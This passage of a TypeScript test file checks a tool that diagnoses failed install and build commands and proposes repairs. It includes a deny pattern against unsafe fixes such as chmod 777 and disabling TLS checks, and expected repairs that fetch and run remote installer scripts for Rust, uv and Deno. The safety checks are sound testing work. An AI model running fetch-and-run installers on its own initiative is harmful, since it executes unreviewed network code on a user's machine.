import { test } from "node:test";
import assert from "node:assert/strict";
import { diagnose, RULE_IDS } from "../src/diagnose.ts";
import type { Blame, DiagnoseInput, Diagnosis } from "../src/types.ts";

type Given = Partial<Omit<DiagnoseInput, "scene">> & { scene?: Partial<DiagnoseInput["scene"]> };

// Every diagnosis made in this file goes through the checks that hold for all of them.
const SAFE_NEVER = /--break-system-packages|sudo (?:npm|pip)|chmod 777|--force|curl [^|]*-k\b|strict-ssl|rm [^|]*lock|\n|\r/;
const seen = new Set<string>();

function ask(output: string, given: Given = {}): Diagnosis {
  const { scene, ...rest } = given;
  const result = diagnose({
    command: "npm ci", exit: 1, output, files: ["README.md", "package.json"], readme: "# thing\n", triedRules: [], ...rest,
    scene: { cwd: ".", entries: ["README.md", "package.json"], scripts: [], tools: { node: "v22.20.0", python3: "3.13.7" }, ...scene },
  });
  seen.add(result.rule);
  assert.ok(RULE_IDS.includes(result.rule), result.rule);
  assert.equal(result.advice !== null, result.blame === "repo" || result.blame === "unknown", `advice of ${result.rule}`);
  if (result.repair?.action === "run") assert.doesNotMatch(result.repair.command, SAFE_NEVER);
  assert.ok(["repo", "machine"].includes(result.blame) || result.repair === null);
  assert.doesNotMatch(`${result.cause}${result.advice ?? ""}`, /[\n!\u2013\u2014]|undefined|null/);
  assert.match(result.cause, /\.$/);
  return result;
}

const command = (d: Diagnosis): string | null => (d.repair?.action === "run" ? d.repair.command : null);

type Row = [rule: string, blame: Blame, repair: RegExp | null, output: string, given?: Given];

const ROWS: Row[] = [
  // M01 to M33: more languages, and what has to be fetched after an install
  ["composer-no-vendor", "repo", /^composer install/, "PHP Fatal error: Uncaught Error: Failed opening required '/home/sprite/x/vendor/autoload.php'", { command: "php artisan serve", exit: 255 }],
  ["composer-lock", "repo", /^composer update/, "Your lock file does not contain a compatible set of packages. Please run composer update.", { command: "composer install", exit: 2 }],
  ["php-extension", "repo", /install -y php-gd$/, "Your lock file does not contain a compatible set of packages.\n  Problem 1\n    - a/b 1.0 requires ext-gd * -> it is missing from your system.", { command: "composer install", exit: 2 }],
  ["php-extension", "repo", null, "    - a/b 1.0 requires ext-frob * -> it is missing", { command: "composer install", exit: 2 }],
  ["laravel-key", "repo", /^cp -n \.env\.example \.env && php artisan key:generate$/, "No application encryption key has been specified.", { command: "php artisan migrate", files: [".env.example"] }],
  ["java-version", "repo", /openjdk-21-jdk/, "[ERROR] Fatal error compiling: error: release version 21 not supported", { command: "mvn package" }],
  ["java-version", "machine", /openjdk-17-jdk/, "has been compiled by a more recent version of the Java Runtime (class file version 61.0)", { command: "java -jar a.jar", readme: "Needs Java 17." }],
  ["java-version", "repo", null, "error: invalid target release: 19", { command: "mvn package" }],
  ["java-home", "repo", /default-jdk$/, "ERROR: JAVA_HOME is not set and no 'java' command could be found in your PATH.", { command: "./gradlew build" }],
  ["gradle-wrapper", "repo", null, "Error: Could not find or load main class org.gradle.wrapper.GradleWrapperMain", { command: "./gradlew build" }],
  ["maven-no-pom", "repo", null, "[ERROR] The goal you specified requires a project to execute but there is no POM in this directory (/home/sprite/x).", { command: "mvn test", files: ["api/pom.xml"] }],
  ["dotnet-sdk", "repo", /--channel 9\.0 /, "A compatible .NET SDK was not found.\n\nRequested SDK version: 9.0.100", { command: "dotnet run" }],
  ["dotnet-no-project", "repo", null, "MSBUILD : error MSB1003: Specify a project or solution file.", { command: "dotnet build", files: ["src/A.csproj"] }],
  ["mix-deps", "repo", /^mix deps\.get$/, "Unchecked dependencies for environment dev:\n* jason (Hex package)", { command: "mix phx.server" }],
  ["git-submodules", "repo", /^git submodule update --init --recursive$/, "CMake Error: The source directory\n  /home/sprite/x/lib/a\n  does not contain a CMakeLists.txt file.", { command: "cmake -B build", files: [".gitmodules", "CMakeLists.txt"] }],
  ["git-lfs", "repo", /git lfs pull$/, "_pickle.UnpicklingError: invalid load key, 'v'.", { command: "python3 run.py" }],
  ["cmake-no-lists", "repo", null, 'CMake Error: The source directory "/home/sprite/x" does not appear to contain CMakeLists.txt.', { command: "cmake .", files: ["src/CMakeLists.txt"] }],
  ["cmake-version", "repo", /pip install cmake$/, "CMake 3.30 or higher is required.  You are running version 3.28.3", { command: "cmake -B build" }],
  ["cmake-version", "repo", /^export CMAKE_POLICY_VERSION_MINIMUM=3\.5$/, "Compatibility with CMake < 3.5 has been removed from CMake.", { command: "cmake -B build" }],
  ["playwright-browsers", "repo", /^npx playwright install --with-deps chromium$/, "Error: browserType.launch: Executable doesn't exist at /home/sprite/.cache/ms-playwright/chromium-1/chrome", { command: "npm test" }],
  ["puppeteer-chrome", "repo", /^npx puppeteer browsers install chrome$/, "Error: Could not find Chrome (ver. 131.0.1).", { command: "npm start" }],
  ["prisma-generate", "repo", /^npx prisma generate$/, "Error: @prisma/client did not initialize yet. Please run \"prisma generate\"", { command: "npm run dev" }],
  ["database-empty", "repo", /^python3 manage\.py migrate$/, "django.db.utils.OperationalError: no such table: auth_user", { command: "python3 manage.py test", files: ["manage.py"] }],
  ["database-empty", "repo", null, 'error: relation "users" does not exist', { command: "npm start" }],
  ["nltk-data", "repo", /^python3 -m nltk\.downloader punkt_tab$/, "LookupError:\n  Resource \u001b[93mpunkt_tab\u001b[0m not found.\n  >>> import nltk".replaceAll(/\u001b\[\d+m/g, ""), { command: "python3 a.py" }],
  ["spacy-model", "repo", /^python3 -m spacy download en_core_web_sm$/, "OSError: [E050] Can't find model 'en_core_web_sm'.", { command: "python3 a.py" }],
  ["numpy-abi", "repo", /pip install "numpy<2"$/, "ValueError: numpy.dtype size changed, may indicate binary incompatibility.", { command: "python3 a.py" }],
  ["next-no-build", "repo", /^npm run build$/, "Error: Could not find a production build in the '.next' directory.", { command: "npm start" }],
  ["bun-lock", "repo", /^bun install --no-frozen-lockfile$/, "error: lockfile had changes, but lockfile is frozen", { command: "bun install --frozen-lockfile" }],
  ["deno-permission", "repo", null, 'error: Uncaught NotCapable: Requires net access to "0.0.0.0:8000", run again with the --allow-net flag', { command: "deno run main.ts" }],
  ["poetry-lock", "repo", /^poetry lock$/, "pyproject.toml changed significantly since poetry.lock was last generated. Run `poetry lock` to fix the lock file.", { command: "poetry install" }],
  ["rust-target", "repo", /^rustup target add wasm32-unknown-unknown$/, "error[E0463]: can't find crate for `core`\n  = note: the `wasm32-unknown-unknown` target may not be installed", { command: "cargo build" }],
  ["rust-nightly", "repo", /override set nightly$/, "error[E0554]: `#![feature]` may not be used on the stable release channel", { command: "cargo build" }],
  ["missing-protoc", "repo", /protobuf-compiler$/, "Could not find `protoc`. If `protoc` is installed, try setting the `PROTOC` environment variable", { command: "cargo build" }],
  ["system-library", "repo", /libasound2-dev$/, "The system library `alsa` required by crate `alsa-sys` was not found.", { command: "cargo build" }],
  ["system-library", "repo", null, "No package 'frob' found", { command: "make" }],
  ["shared-library", "repo", /install -y libgl1$/, "ImportError: libGL.so.1: cannot open shared object file: No such file or directory", { command: "python3 a.py" }],
  ["shared-library", "repo", null, "error while loading shared libraries: libfrob.so.3: cannot open shared object file", { command: "./a" }],
  ["gem-native", "repo", /build-essential ruby-dev$/, "Gem::Ext::BuildError: ERROR: Failed to build gem native extension.", { command: "bundle install" }],
  ["missing-tool", "repo", /deno\.land\/install\.sh/, "bash: line 1: deno: command not found", { command: "deno task start", exit: 127 }],
  ["missing-tool", "machine", /^npm install -g typescript$/, "bash: line 1: tsc: command not found", { command: "tsc -p .", exit: 127, readme: "Requires tsc." }],
  // npm
  ["npm-no-lock", "repo", /^npm install --no-audit --no-fund$/, "npm error code EUSAGE\nnpm error\nnpm error The `npm ci` command can only install with an existing package-lock.json or\nnpm error npm-shrinkwrap.json with lockfileVersion >= 1."],
  ["npm-lock-out-of-sync", "repo", /^npm install --no-audit --no-fund$/, "npm ERR! code EUSAGE\nnpm ERR! `npm ci` can only install packages when your package.json and package-lock.json or npm-shrinkwrap.json are in sync. Please update your lock file.\nnpm ERR! Missing: left-pad@1.3.0 from lock file"],
  ["npm-peer-conflict", "repo", /legacy_peer_deps/, "npm error code ERESOLVE\nnpm error ERESOLVE could not resolve\nnpm error Could not resolve dependency:\nnpm error peer react@\"^17\" from old-ui@1.0.0"],
  ["npm-no-package-json", "repo", null, "npm error code ENOENT\nnpm error syscall open\nnpm error enoent Could not read package.json: Error: ENOENT: no such file or directory, open '/home/sprite/thing/package.json'", { files: ["web/package.json"], scene: { entries: ["web"] } }],
  ["npm-not-found", "repo", null, "npm error code E404\nnpm error 404 Not Found - GET https://registry.npmjs.org/@acme%2fprivate - Not found\nnpm error 404  '@acme/private@^1.0.0' is not in this registry."],
  ["npm-login", "repo", null, "npm error code ENEEDAUTH\nnpm error need auth This command requires you to be logged in"],
  ["npm-no-version", "repo", null, "npm error code ETARGET\nnpm error notarget No matching version found for left-pad@99.0.0."],
  ["npm-engine", "repo", /nvm install 20$/, "npm error code EBADENGINE\nnpm error engine Unsupported engine\nnpm error notsup Required: {\"node\":\">=18 <21\"}\nnpm error notsup Actual:   {\"npm\":\"10.9.3\",\"node\":\"v22.20.0\"}".replace(">=18 <21", "^20.1.0")],
  ["npm-engine", "repo", /nvm install 24$/, 'error thing@1.0.0: The engine "node" is incompatible with this module. Expected version ">=24". Got "22.20.0"', { command: "yarn install" }],
  ["npm-git-blocked", "repo", /^export npm_config_allow_git=all$/, "npm error code EALLOWGIT\nnpm error Refusing to fetch \"github:a/b\""],
  ["npm-platform", "repo", null, "npm error code EBADPLATFORM\nnpm error notsup Unsupported platform for fsevents@2.3.3: wanted {\"os\":\"darwin\"}"],
  ["npm-workspace", "repo", null, 'npm error code EUNSUPPORTEDPROTOCOL\nnpm error Unsupported URL Type "workspace:": workspace:*'],
  ["npm-global-permission", "machine", /npm_config_prefix/, "npm error code EACCES\nnpm error syscall mkdir\nnpm error path /usr/lib/node_modules/x", { command: "npm install -g x" }],
  ["node-openssl", "repo", /openssl-legacy-provider/, "Error: error:0308010C:digital envelope routines::unsupported\n  code: 'ERR_OSSL_EVP_UNSUPPORTED'"],
  ["node-bindings", "repo", /^npm rebuild$/, "Error: Could not locate the bindings file. Tried:\n -> /home/sprite/thing/node_modules/better-sqlite3/build/better_sqlite3.node", { command: "npm start" }],
  ["node-missing-file", "repo", /^npm run build$/, "node:internal/modules/cjs/loader:1386\n  throw err;\n\nError: Cannot find module '/home/sprite/thing/dist/index.js'\n    at Function._resolveFilename\n  code: 'MODULE_NOT_FOUND',", { command: "npm start", scene: { scripts: ["build", "start"], entries: ["package.json", "node_modules"] } }],
  ["node-missing-file", "repo", /^npm install .* && npm run build$/, "Error: Cannot find module './dist/index.js'", { command: "node cli.js", scene: { scripts: ["build"] } }],
  ["node-missing-module", "repo", /^npm install --no-audit --no-fund$/, "Error: Cannot find module 'dotenv'\nRequire stack:\n- /home/sprite/thing/index.js", { command: "node index.js" }],
  ["node-missing-module", "repo", /^npm install --no-audit --no-fund$/, "> thing@1.0.0 dev\n> vite\n\nsh: 1: vite: not found", { command: "npm run dev", exit: 127 }],
  ["node-missing-module", "repo", /^pnpm install$/, "sh: 1: next: not found\n ELIFECYCLE  Command failed.", { command: "pnpm dev" }],
  ["node-undeclared-module", "repo", /^npm install --no-save @acme\/log$/, "Error [ERR_MODULE_NOT_FOUND]: Cannot find package '@acme/log' imported from /home/sprite/thing/a.js", { command: "node a.js", scene: { entries: ["node_modules", "package.json"] } }],
  ["node-module-format", "repo", null, "SyntaxError: Cannot use import statement outside a module", { command: "node a.js" }],
  ["pnpm-lock", "repo", /--no-frozen-lockfile$/, " ERR_PNPM_OUTDATED_LOCKFILE  Cannot install with \"frozen-lockfile\" because pnpm-lock.yaml is not up to date with package.json", { command: "pnpm install --frozen-lockfile" }],
  ["yarn-lock", "repo", /^yarn install$/, "error Your lockfile needs to be updated, but yarn was run with `--frozen-lockfile`.", { command: "yarn --frozen-lockfile" }],
  ["yarn-lock", "repo", /--no-immutable$/, "➤ YN0028: │ The lockfile would have been modified by this install, which is explicitly forbidden.", { command: "yarn install --immutable" }],
  ["missing-package-manager", "repo", /^npm install -g pnpm$/, "/home/sprite/.momos/s1.1/cmd: line 1: pnpm: command not found", { command: "pnpm install", exit: 127 }],
  ["missing-package-manager", "machine", /^npm install -g pnpm$/, "bash: line 1: pnpm: command not found", { command: "pnpm install", exit: 127, readme: "## Requirements\n\n- Node 22\n- pnpm 9\n" }],
  ["missing-package-manager", "repo", /astral\.sh\/uv/, "bash: line 1: uv: command not found", { command: "uv sync", exit: 127 }],

  // Python
  ["py-externally-managed", "repo", /^python3 -m venv \.venv && \. \.venv\/bin\/activate$/, "error: externally-managed-environment\n\n× This environment is externally managed\n╰─> To install Python packages system-wide, try apt install", { command: "pip install -r requirements.txt" }],
  ["py-ensurepip", "machine", /apt-get install -y python3-venv$/, "The virtual environment was not created successfully because ensurepip is not\navailable.  On Debian/Ubuntu systems, you need to install the python3-venv\npackage\n    apt install python3.13-venv\nensurepip is not available", { command: "python3 -m venv .venv" }],
  ["py-no-python", "repo", /^python3 -m venv/, "bash: line 1: python: command not found", { command: "python app.py", exit: 127 }],
  ["py-no-python", "repo", null, "bash: line 1: pip: command not found", { command: "pip install x", exit: 127, scene: { tools: { node: "v22" } } }],
  ["py-missing-module", "repo", /pip install -r requirements\.txt$/, "Traceback (most recent call last):\n  File \"/home/sprite/thing/app.py\", line 1, in <module>\n    import flask\nModuleNotFoundError: No module named 'flask'", { command: "python3 app.py", files: ["app.py", "requirements.txt"] }],
  ["py-missing-module", "repo", /pip install pyyaml$/, "ModuleNotFoundError: No module named 'yaml'", { command: "python3 app.py", files: ["app.py"] }],
  ["py-missing-module", "repo", /^export PYTHONPATH="\$PWD\/src"$/, "ModuleNotFoundError: No module named 'thing.core'", { command: "python3 -m pytest", files: ["src/thing/core.py"] }],
  ["py-requirements-missing", "repo", null, "ERROR: Could not open requirements file: [Errno 2] No such file or directory: 'requirements.txt'", { command: "pip install -r requirements.txt", files: ["backend/requirements.txt"] }],
  ["py-wrong-version", "repo", /--python 3\.11 /, "ERROR: Package 'thing' requires a different Python: 3.14.0 not in '<3.12,>=3.8'", { command: "pip install ." }],
  ["py-wrong-version", "machine", /--python 3\.11 /, "ERROR: Package 'thing' requires a different Python: 3.14.0 not in '<3.12'", { command: "pip install .", readme: "Needs Python 3.11." }],
  ["py-pkg-resources", "repo", /pip install "setuptools<82"$/, "ModuleNotFoundError: No module named 'pkg_resources'", { command: "python3 app.py" }],
  ["py-pkg-resources", "repo", /PIP_CONSTRAINT/, "error: subprocess-exited-with-error\n× Getting requirements to build wheel did not run successfully.\n  ModuleNotFoundError: No module named 'distutils'", { command: "pip install ." }],
  ["py-not-installable", "repo", null, "ERROR: Directory '.' is not installable. Neither 'setup.py' nor 'pyproject.toml' found.", { command: "pip install ." }],
  ["py-no-version", "repo", null, "ERROR: Could not find a version that satisfies the requirement numpy==1.0.1 (from versions: 1.3.0)\nERROR: No matching distribution found for numpy==1.0.1", { command: "pip install numpy==1.0.1" }],
  ["uv-lock", "repo", /^uv lock$/, "error: The lockfile at `uv.lock` needs to be updated, but `--locked` was provided.", { command: "uv sync --locked" }],
  ["missing-headers", "repo", /libpq-dev$/, "Error: pg_config executable not found.", { command: "pip install psycopg2" }],

  // compilers and other languages
  ["missing-compiler", "repo", /build-essential$/, "npm error gyp ERR! stack Error: not found: make\nnpm error gyp ERR! not ok"],
  ["missing-compiler", "repo", /build-essential$/, "error: linker `cc` not found\n  |\n  = note: No such file or directory (os error 2)", { command: "cargo build", exit: 101 }],
  ["cargo-no-manifest", "repo", null, "error: could not find `Cargo.toml` in `/home/sprite/thing` or any parent directory", { command: "cargo run", exit: 101 }],
  ["cargo-rustc-old", "repo", /^rustup /, "error: rustc 1.75.0 is not supported by the following package:\n  foo@1.0.0 requires rustc 1.85", { command: "cargo build", exit: 101 }],
  ["cargo-locked", "repo", /^cargo update --workspace$/, "error: cannot update the lock file /home/sprite/thing/Cargo.lock because --locked was passed to prevent this", { command: "cargo build --locked", exit: 101 }],
  ["go-no-mod", "repo", null, "go: go.mod file not found in current directory or any parent directory; see 'go help modules'", { command: "go run ." }],
  ["go-sum", "repo", /^go mod tidy$/, "main.go:4:2: missing go.sum entry for module providing package example.org/x", { command: "go build" }],
  ["go-version", "machine", /^export GOTOOLCHAIN=auto$/, "go: go.mod requires go >= 1.26 (running go 1.25.1; GOTOOLCHAIN=local)", { command: "go build" }],
  ["go-version", "repo", null, "go: go.mod requires go >= 1.26 (running go 1.20)", { command: "go build" }],
  ["bundler-frozen", "repo", /frozen false$/, "Your lockfile needs to be updated, but it can't be because frozen mode is set.", { command: "bundle install" }],
  ["bundler-platform", "repo", /x86_64-linux$/, "Your bundle only supports platforms [\"arm64-darwin-23\"] but your local platform is x86_64-linux.", { command: "bundle install" }],
  ["bundler-ruby", "repo", null, "Your Ruby version is 3.4.6, but your Gemfile specified 3.1.2", { command: "bundle install", exit: 18 }],
  ["bundler-version", "repo", /^gem install bundler -v 2\.4\.1$/, "Could not find 'bundler' (2.4.1) required by your /home/sprite/thing/Gemfile.lock.", { command: "bundle install" }],
  ["gem-permission", "machine", /GEM_HOME/, "ERROR:  While executing gem ... (Gem::FilePermissionError)\n    You don't have write permissions for the /var/lib/gems/3.3.0 directory.", { command: "gem install x" }],
  ["make-no-target", "repo", null, "make: *** No rule to make target 'setup'.  Stop.", { command: "make setup", exit: 2 }],
  ["make-no-makefile", "repo", null, "make: *** No targets specified and no makefile found.  Stop.", { command: "make", exit: 2 }],
  ["make-separator", "repo", null, "Makefile:3: *** missing separator.  Stop.", { command: "make", exit: 2 }],

  // Docker, git, addresses
  ["docker-absent", "machine", null, "bash: line 1: docker: command not found", { command: "docker compose up -d", exit: 127 }],
  ["docker-absent", "machine", null, "Cannot connect to the Docker daemon at unix:///var/run/docker.sock. Is the docker daemon running?", { command: "docker build ." }],
  ["docker-compose-old", "repo", /docker compose "\$@"/, "bash: line 1: docker-compose: command not found", { command: "docker-compose up -d", exit: 127, scene: { tools: { docker: "28" } } }],
  ["docker-image-missing", "repo", null, "Error response from daemon: pull access denied for acme/x, repository does not exist or may require 'docker login'", { command: "docker run acme/x" }],
  ["git-ssh", "repo", /insteadOf/, "git@github.com: Permission denied (publickey).\nfatal: Could not read from remote repository.", { command: "git submodule update --init", exit: 128 }],
  ["url-gone", "repo", null, "curl: (22) The requested URL returned error: 404", { command: "curl -fO https://example.org/x", exit: 22 }],

  // settings, databases, ports
  ["env-file-missing", "repo", /^cp -n \.env\.example \.env$/, "node: .env: not found", { command: "node --env-file=.env a.js", exit: 9, files: [".env.example"] }],
  ["env-file-missing", "repo", null, "cp: cannot stat '.env.example': No such file or directory", { command: "cp .env.example .env" }],
  ["env-file-missing", "key", null, "env file /home/sprite/thing/.env not found: stat /home/sprite/thing/.env: no such file or directory", { command: "docker compose up", readme: "Put STRIPE_KEY=... into `.env`." }],
  ["env-var-missing", "key", null, "openai.OpenAIError: The api_key client option must be set either by passing api_key to the client or by setting the OPENAI_API_KEY environment variable", { command: "python3 a.py", readme: "Set OPENAI_API_KEY first." }],
  ["env-var-missing", "repo", null, "  File \"<frozen os>\", line 685, in __getitem__\nKeyError: 'STRIPE_KEY'", { command: "python3 a.py" }],
  ["env-var-missing", "repo", /^cp -n \.env\.example \.env$/, "Error: Missing required environment variable: DATABASE_URL\n    at a.js:3", { command: "node a.js", files: [".env.example"] }],
  ["env-var-missing", "repo", null, "Error: SESSION_SECRET must be set", { command: "node a.js" }],
  ["api-key-missing", "key", null, "Error: Missing API key", { command: "npm start", readme: "You need an API key from OpenAI." }],
  ["api-key-missing", "key", null, "Error: access token is required", { command: "npm start", readme: "Create an access token first." }],
  ["api-key-missing", "repo", null, "Error: Missing API key", { command: "npm start" }],
  ["api-key-missing", "repo", null, "Error: Missing API key", { command: "npm start", readme: "You don't need an API key." }],
  ["env-var-missing", "repo", null, "Error: Missing API key\nMissing environment variable: OPENAI_API_KEY", { command: "npm start" }],
  ["local-database", "repo", null, "Error: connect ECONNREFUSED 127.0.0.1:5432\n    at TCPConnectWrap.afterConnect\n  code: 'ECONNREFUSED',", { command: "npm start" }],
  ["local-database", "repo", /redis-server/, "redis.exceptions.ConnectionError: Error 111 connecting to localhost:6379. Connection refused.", { command: "python3 a.py" }],
  ["local-database", "repo", null, "MongoServerSelectionError: connect ECONNREFUSED ::1:27017", { command: "npm start" }],
  ["local-database", "machine", null, "connection to server at \"localhost\" (127.0.0.1), port 5432 failed: Connection refused", { command: "npm run migrate", readme: "You need PostgreSQL 16 running." }],
  ["local-database", "repo", /docker compose up -d$/, "Error: getaddrinfo ENOTFOUND postgres", { command: "npm start", files: ["compose.yaml"], scene: { tools: { docker: "28" } } }],
  ["local-service", "repo", null, "curl: (7) Failed to connect to localhost port 3000 after 0 ms: Couldn't connect to server", { command: "curl localhost:3000", exit: 7 }],
  ["port-privileged", "repo", null, "Error: listen EACCES: permission denied 0.0.0.0:80", { command: "node a.js" }],

  // apt
  ["apt-lists", "machine", /^sudo apt-get update$/, "E: Unable to locate package ffmpeg", { command: "sudo apt install -y ffmpeg", exit: 100 }],
  ["apt-no-package", "repo", null, "E: Unable to locate package libfoo1", { command: "sudo apt update && sudo apt install -y libfoo1", exit: 100 }],
  ["apt-needs-root", "repo", null, "E: Could not open lock file /var/lib/dpkg/lock-frontend - open (13: Permission denied)\nE: Unable to acquire the dpkg frontend lock (/var/lib/dpkg/lock-frontend), are you root?", { command: "apt install -y jq", exit: 100 }],
  ["apt-lock", "machine", /Lock::Timeout/, "E: Could not get lock /var/lib/dpkg/lock-frontend. It is held by process 812 (unattended-upgr)", { command: "sudo apt install -y jq", exit: 100 }],
  ["apt-prompt", "machine", /Assume-Yes/, "After this operation, 1 MB will be used.\nDo you want to continue? [Y/n] Abort.", { command: "sudo apt install jq" }],

  // his own shallow clone
  ["git-branches", "machine", /^git fetch -q --depth 1 --tags origin /, "error: pathspec 'main' did not match any file(s) known to git", { command: "git checkout main" }],
  ["git-branches", "machine", /^git fetch /, "fatal: invalid reference: dev", { command: "git switch dev", exit: 128 }],
  ["git-branches", "repo", null, "error: pathspec 'mian' did not match any file(s) known to git", { command: "git checkout mian", triedRules: ["git-branches"] }],
  ["git-branches", "machine", null, "error: pathspec '1a2b3c4' did not match any file(s) known to git", { command: "git checkout 1a2b3c4", triedRules: ["git-branches"] }],
  ["git-pull", "reader", null, "You are not currently on a branch.\nPlease specify which branch you want to merge with.", { command: "git pull" }],
  ["git-pull", "machine", null, "You are not currently on a branch.", { command: "git pull && npm ci" }],

  // a program that Python didn't find, and a folder that it didn't find
  ["missing-tool", "repo", /install -y ffmpeg$/, "  File \"/usr/lib/python3.13/subprocess.py\", line 1972, in _execute_child\n    raise child_exception_type(errno_num, err_msg, err_filename)\nFileNotFoundError: [Errno 2] No such file or directory: 'ffmpeg'", { command: "python3 a.py" }],
  ["no-such-file", "repo", null, "  File \"/usr/lib/python3.13/subprocess.py\", line 1972, in _execute_child\nFileNotFoundError: [Errno 2] No such file or directory: 'frontend'", { command: "python3 a.py" }],

  // generic
  ["permission-denied", "repo", /^chmod \+x setup\.sh$/, "/home/sprite/.momos/s1.1/cmd: line 1: ./setup.sh: Permission denied", { command: "./setup.sh", exit: 126, files: ["setup.sh"] }],
  ["permission-denied", "repo", null, "mkdir: cannot create directory '/opt/thing': Permission denied", { command: "./setup.sh" }],
  ["script-line-endings", "repo", /^sed -i 's\/\\r\$\/\/' setup\.sh$/, "bash: ./setup.sh: /bin/bash^M: bad interpreter: No such file or directory", { command: "./setup.sh", exit: 126, files: ["setup.sh"] }],
  ["missing-tool", "repo", /apt-get install -y ffmpeg$/, "bash: line 1: ffmpeg: command not found", { command: "ffmpeg -i a b", exit: 127 }],
  ["missing-tool", "machine", /apt-get install -y ffmpeg$/, "bash: line 1: ffmpeg: command not found", { command: "ffmpeg -i a b", exit: 127, readme: "You need `ffmpeg`." }],
  ["missing-tool", "repo", /^curl .*rustup\.rs/, "sh: 1: cargo: not found", { command: "pnpm test:rust", exit: 1 }],
  ["missing-tool", "machine", /^curl .*rustup\.rs/, "sh: 1: cargo: not found", { command: "cargo test", exit: 127, readme: "You need Rust." }],
  ["missing-tool", "repo", null, "bash: line 1: frobnicate: command not found", { command: "frobnicate --all", exit: 127 }],
  ["no-such-file", "repo", null, "python3: can't open file '/home/sprite/thing/main.py': [Errno 2] No such file or directory", { command: "python3 main.py", exit: 2 }],
  ["no-such-file", "repo", null, "bash: line 1: cd: web: No such file or directory", { command: "cd web && npm ci" }],
  ["does-not-compile", "repo", null, "src/a.ts(3,1): error TS2322: Type 'string' is not assignable to type 'number'.", { command: "npm run build" }],

  // his own bad luck
  ["network", "luck", null, "npm error code EAI_AGAIN\nnpm error syscall getaddrinfo\nnpm error request to https://registry.npmjs.org/x failed, reason: getaddrinfo EAI_AGAIN registry.npmjs.org"],
  ["network", "luck", null, "fatal: unable to access 'https://github.com/a/b/': Could not resolve host: github.com", { command: "git clone https://github.com/a/b", exit: 128 }],
  ["network", "luck", null, "WARNING: Retrying (Retry(total=0, connect=None)) after connection broken by 'X'\nERROR: Could not find a version that satisfies the requirement flask (from versions: none)\nERROR: No matching distribution found for flask", { command: "pip install flask" }],
  ["network", "luck", null, "go: example.org/x: Get \"https://proxy.golang.org/x\": dial tcp: lookup proxy.golang.org on 127.0.0.53:53: no such host", { command: "go build" }],
  ["network", "luck", null, "Error: connect ECONNREFUSED 104.16.1.35:443"],
  ["rate-limited", "luck", null, "toomanyrequests: You have reached your pull rate limit.", { command: "docker pull x" }],
  ["rate-limited", "luck", null, "curl: (22) The requested URL returned error: 429", { command: "curl -f https://x.org", exit: 22 }],
  ["disk-full", "machine", null, "npm error code ENOSPC\nnpm error nospc ENOSPC: no space left on device, write"],
  ["watchers", "machine", /max_user_watches/, "Error: ENOSPC: System limit for number of file watchers reached, watch '/home/sprite/thing/src'", { command: "npm run dev" }],
  ["killed", "machine", null, "building...", { command: "npm run build", exit: 137 }],
  ["killed", "machine", null, "c++: fatal error: Killed signal terminated program cc1plus\nmake: *** [Makefile:3: a.o] Error 1", { command: "make", exit: 2 }],
  ["node-heap", "machine", /max-old-space-size/, "FATAL ERROR: Reached heap limit Allocation failed - JavaScript heap out of memory", { command: "npm run build", exit: 134 }],
  ["no-screen", "machine", null, "[12:0101/1:ERROR:ozone_platform_x11.cc(245)] Missing X server or $DISPLAY\n[12:0101/1:ERROR:env.cc(257)] The platform failed to initialize.  Exiting.", { command: "npm start" }],
  ["no-screen", "machine", null, "_tkinter.TclError: no display name and no $DISPLAY environment variable", { command: "python3 timer.py" }],
  ["no-screen", "machine", null, `qt.qpa.xcb: could not connect to display localhost:10.0\n${"trace\n".repeat(60)}`, { command: "python3 a.py", exit: 134 }],
  ["no-gpu", "machine", null, "RuntimeError: No CUDA GPUs are available", { command: "python3 train.py" }],
  ["no-gpu", "machine", null, "RuntimeError: Found no NVIDIA driver on your system. Please check that you have an NVIDIA GPU", { command: "python3 train.py" }],
  ["sudo-password", "machine", null, "sudo: a terminal is required to read the password; either use the -S option", { command: "sudo make install" }],
  ["prompt", "machine", null, "Your name: Traceback (most recent call last):\nEOFError: EOF when reading a line", { command: "python3 a.py" }],

  // no command at all
  ["not-a-command", "reader", null, "bash: line 1: added: command not found", { command: "added 120 packages in 3s", exit: 127 }],
  ["not-a-command", "reader", null, "bash: line 1: $: command not found", { command: "$ npm install", exit: 127 }],
  ["not-a-command", "reader", null, "bash: line 1: Server: command not found", { command: "Server listening on 3000", exit: 127 }],
  ["not-a-command", "reader", null, "/home/sprite/.momos/s1.1/cmd: line 1: syntax error near unexpected token `newline'", { command: "tool <your-key>", exit: 2 }],
  ["not-a-command", "reader", null, "bash: line 1: your-key: No such file or directory", { command: "tool <your-key> run" }],

  ["unknown", "unknown", null, "Segmentation fault (core dumped)", { command: "./a.out", exit: 139 }],
  ["unknown", "unknown", null, "", { command: "make test" }],
];

for (const [index, [rule, blame, repair, output, given]] of ROWS.entries()) {
  test(`${index + 1}. ${rule} (${blame}): ${output.split("\n").find((line) => line.trim())?.slice(0, 60) ?? "no output"}`, () => {
    const result = ask(output, given);
    assert.equal(result.rule, rule);
    assert.equal(result.blame, blame);
    if (repair === null) assert.equal(result.repair, null);
    else assert.match(command(result) ?? "no repair", repair);
  });
}

// ---------------------------------------------------------------- exact words

test("the two sentences of the reference, word for word", () => {
  const lock = ask("npm error `npm ci` can only install packages when your package.json and package-lock.json are in sync.");
  assert.equal(lock.cause, "package.json and package-lock.json don't agree, so npm refuses to install.");
  assert.equal(lock.advice, "Run `npm install` and commit the new package-lock.json. It worked for you because your node_modules folder was already there.");
  const script = ask('npm error Missing script: "biuld"\nnpm error\nnpm error To see a list of scripts, run:\nnpm error   npm run', { command: "npm run biuld", scene: { scripts: ["start", "test"] } });
  assert.deepEqual(script, {
    rule: "npm-missing-script", blame: "repo", cause: "package.json has no script called biuld.",
    advice: "Add the script biuld, or name the right one in the README.", repair: null,
  });
  const unknown = ask("boom");
  assert.equal(unknown.cause, "It fails, and I don't know why. The end of the output is below.");
  assert.equal(unknown.advice, "Try it on a machine that has never seen the project.");
});

test("advice names the repair he tried, and says so where it goes further", () => {
  const cases: [string, string, RegExp, Given?][] = [
    ["py-missing-module", "ModuleNotFoundError: No module named 'thing'", /`export PYTHONPATH="\$PWD\/src"`/, { command: "python3 -m thing", files: ["src/thing/core.py"] }],
    ["node-bindings", "Error: Could not locate the bindings file. Tried:", /`npm rebuild`/],
    ["node-openssl", "code: 'ERR_OSSL_EVP_UNSUPPORTED'", /old-OpenSSL switch/],
    ["npm-peer-conflict", "npm error code ERESOLVE", /`legacy-peer-deps=true`/],
    ["npm-git-blocked", "npm error code EALLOWGIT", /`allow-git=all`/],
